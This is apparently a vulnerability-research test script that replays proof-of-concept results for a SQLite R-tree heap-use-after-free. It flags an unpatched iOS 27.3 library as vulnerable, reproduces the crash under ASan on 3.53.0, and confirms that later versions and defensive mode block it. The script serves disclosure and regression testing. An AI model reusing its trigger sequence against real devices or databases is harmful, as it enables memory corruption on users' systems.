#!/bin/sh
# rtree-119378 (wave 25) - replay of the key results (lab Linux x86_64 + static iOS 27.3).
# Lab/static only: no device test (COM.md d367d03). Exit 0 = everything matched.
#
#   Static : tools/apple_check_nodewrite.py -> nodeWrite 0x19e91cbe0, guard d21bd37c ABSENT
#   Lab A  : upstream rtreeI 2.x sequence, 3.53.0 ASan heap-use-after-free (nodeHashLookup);
#            3.54.0 / 3.55.0 -> "database disk image is malformed"
#   Lab B  : kvs.sqlitedb-like two-phase flow (VACUUM main INTO on a READONLY source, then
#            DELETE on the RW copy): 3.53.0 ASan UAF; 3.54.0 -> malformed; defensive ON ->
#            "cannot create triggers on shadow tables"
#   Lab C  : negative - rtree vtab created in vacuum_db, trigger body resolves to main.x
#            ("no such table: main.x_rowid")
set -e
HERE=$(cd "$(dirname "$0")" && pwd)
W=${WORK:-/tmp/rtree-119378}
AMAL=${AMAL_DIR:-/tmp/nb-sq}
DYLIB=${LIBSQLITE:-/tmp/nb/ios/libsqlite3.dylib}
PY=${NB_PY:-/tmp/nb-ios-venv/bin/python}
LOGS="$HERE/logs"
OUT="$W/out"
mkdir -p "$LOGS" "$OUT"

if [ ! -x "$W/sqlite3_353_asan" ] || [ ! -x "$W/sqlite3_355" ]; then
  WORK="$W" AMAL_DIR="$AMAL" sh "$HERE/build.sh" > "$LOGS/build.txt" 2>&1
fi
S353="$W/sqlite3_353"
SASAN="$W/sqlite3_353_asan"
S354="$W/sqlite3_354"
S355="$W/sqlite3_355"
ASAN="detect_leaks=0"

pass=0; fail=0
ok()   { pass=$((pass+1)); echo "PASS  $1"; }
bad()  { fail=$((fail+1)); echo "FAIL  $1"; }
need() { if grep -q "$2" "$3"; then ok "$1"; else bad "$1 (pattern: $2 in $3)"; fi; }

# ---------------------------------------------------------------- static 27.3
if [ -f "$DYLIB" ]; then
  LIBSQLITE="$DYLIB" "$PY" "$HERE/tools/apple_check_nodewrite.py" > "$LOGS/static_nodewrite.txt" 2>&1 || true
  need "static: nodeWrite 0x19e91cbe0 located in 27.3" "nodeWrite 0x19e91cbe0: size 0x244, 145 insns" "$LOGS/static_nodewrite.txt"
  need "static: guard d21bd37c ABSENT in 27.3" "RESULT VULNERABLE (guard absent)" "$LOGS/static_nodewrite.txt"
else
  bad "static: missing $DYLIB"
fi

# ---------------------------------------------------------------- Lab A: upstream sequence
rm -f "$OUT"/std*.db
{ printf '.dbconfig defensive off\n'; cat "$HERE/poc/build_std.sql"; } | "$S353" "$OUT/std.db" > /dev/null
cp "$OUT/std.db" "$OUT/std_asan.db"; cp "$OUT/std.db" "$OUT/std_354.db"; cp "$OUT/std.db" "$OUT/std_355.db"
printf '.dbconfig defensive off\nINSERT INTO t1 VALUES(1000,0,1,0,1);\nSELECT count(*) FROM t1;\nSELECT * FROM t1 WHERE id=25;\n' \
  | ASAN_OPTIONS=$ASAN "$SASAN" "$OUT/std_asan.db" > "$LOGS/labA_std_asan.txt" 2>&1 || true
need "Lab A: 3.53.0 ASan heap-use-after-free in nodeHashLookup" "SUMMARY: AddressSanitizer: heap-use-after-free .* in nodeHashLookup" "$LOGS/labA_std_asan.txt"
printf '.dbconfig defensive off\nINSERT INTO t1 VALUES(1000,0,1,0,1);\n' | "$S354" "$OUT/std_354.db" > "$LOGS/labA_std_354.txt" 2>&1 || true
need "Lab A: 3.54.0 rejects (malformed)" "database disk image is malformed" "$LOGS/labA_std_354.txt"
printf '.dbconfig defensive off\nINSERT INTO t1 VALUES(1000,0,1,0,1);\n' | "$S355" "$OUT/std_355.db" > "$LOGS/labA_std_355.txt" 2>&1 || true
need "Lab A: 3.55.0 rejects (malformed)" "database disk image is malformed" "$LOGS/labA_std_355.txt"

# ---------------------------------------------------------------- Lab B: kvs-like two-phase flow
rm -f "$OUT"/k2*.db
"$S353" "$OUT/k2.db" < "$HERE/poc/build_k2.sql" > /dev/null
"$S353" "file:$OUT/k2.db?mode=ro" "VACUUM main INTO '$OUT/k2copy.db';" > "$LOGS/labB_phase1.txt" 2>&1; echo "rc=$?" >> "$LOGS/labB_phase1.txt"
need "Lab B phase 1: VACUUM main INTO on READONLY source succeeds (defensive ON)" "rc=0" "$LOGS/labB_phase1.txt"
cp "$OUT/k2copy.db" "$OUT/k2_asan.db"; cp "$OUT/k2copy.db" "$OUT/k2_354.db"; cp "$OUT/k2copy.db" "$OUT/k2_def.db"
DEL="delete from kvs_value where domain not in ('com.apple.itunesstored','com.apple.mobile.iTunes.store');"
printf '.dbconfig defensive off\n%s\n' "$DEL" | ASAN_OPTIONS=$ASAN "$SASAN" "$OUT/k2_asan.db" > "$LOGS/labB_phase2_asan.txt" 2>&1 || true
need "Lab B phase 2: 3.53.0 ASan heap-use-after-free in nodeHashLookup" "SUMMARY: AddressSanitizer: heap-use-after-free .* in nodeHashLookup" "$LOGS/labB_phase2_asan.txt"
printf '.dbconfig defensive off\n%s\n' "$DEL" | "$S354" "$OUT/k2_354.db" > "$LOGS/labB_phase2_354.txt" 2>&1 || true
need "Lab B phase 2: 3.54.0 rejects (malformed)" "database disk image is malformed" "$LOGS/labB_phase2_354.txt"
printf '%s\n' "$DEL" | "$S353" "$OUT/k2_def.db" > "$LOGS/labB_phase2_defensive_on.txt" 2>&1 || true
need "Lab B phase 2: defensive ON blocks the shadow trigger at schema load" "cannot create triggers on shadow tables" "$LOGS/labB_phase2_defensive_on.txt"
cp "$OUT/k2copy.db" "$OUT/k2_nonasan.db"
( printf '.dbconfig defensive off\n%s\n' "$DEL" | "$S353" "$OUT/k2_nonasan.db" > "$LOGS/labB_phase2_nonasan.txt" 2>&1; echo "rc=$?" >> "$LOGS/labB_phase2_nonasan.txt" ) || true
echo "note  Lab B phase 2 non-ASan 3.53.0: $(tail -1 "$LOGS/labB_phase2_nonasan.txt") (glibc: crash on the dangling node)"

# ---------------------------------------------------------------- Lab C: negative (name resolution)
rm -f "$OUT"/v1*.db
"$S353" "$OUT/v1.db" < "$HERE/poc/build_v1.sql" > /dev/null
"$S353" "file:$OUT/v1.db?mode=ro" "VACUUM main INTO '$OUT/v1out.db';" > "$LOGS/labC_v1.txt" 2>&1 || true
need "Lab C: trigger INSERT INTO x resolves to main.x (read-only), not vacuum_db.x" "no such table: main.x_rowid" "$LOGS/labC_v1.txt"

echo "run_all: $pass pass, $fail fail"
[ "$fail" -eq 0 ]
